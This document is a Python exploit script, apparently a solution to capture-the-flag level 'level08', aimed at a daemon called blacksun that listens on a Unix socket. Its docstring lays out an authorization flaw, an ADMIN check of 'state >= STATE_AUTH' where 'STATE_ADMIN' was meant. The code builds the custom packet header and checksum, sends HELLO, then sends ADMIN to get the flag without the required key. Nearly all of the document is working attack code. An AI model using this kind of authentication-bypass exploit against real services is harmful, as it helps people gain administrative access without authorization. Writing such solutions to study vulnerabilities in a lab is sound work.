#!/usr/bin/env python3
"""
level08 exploit — talk to the blacksun daemon over its Unix socket.

The ADMIN gate uses `state >= STATE_AUTH` instead of `== STATE_ADMIN`, so sending
HELLO (which raises state to AUTH) is enough to then send ADMIN and get the flag,
without ever providing the 32-byte key the AUTH step normally requires.

Wire format (from blacksun.c):
  byte 0        : version(3 bits) | state(2 bits) << 3 | cmd(3 bits) << 5
  bytes 1..4    : length  (u32, little-endian)
  bytes 5..6    : checksum (u16, little-endian)
  byte 7        : padding
  then          : payload
"""
import socket


def checksum(buf):
    acc = 0
    for i, b in enumerate(buf):
        acc ^= b ^ (i & 0xFF)
    return acc & 0xFFFF


def header(version, state, cmd, length, csum):
    b0 = (version & 7) | ((state & 3) << 3) | ((cmd & 7) << 5)
    return bytes([b0]) + length.to_bytes(4, "little") + csum.to_bytes(2, "little") + b"\x00"


def main():
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect("/run/blacksun/blacksun.sock")

    p = (0xDEAD).to_bytes(2, "little")          # HELLO magic
    s.sendall(header(1, 0, 0, len(p), checksum(p)) + p)
    print(s.recv(1024))                         # HELLO OK -> state becomes AUTH

    s.sendall(header(1, 0, 2, 0, 0))            # ADMIN, no payload (the >= bug lets it through)
    print(s.recv(1024))                         # ACCESS GRANTED\nFLAG=...


if __name__ == "__main__":
    main()
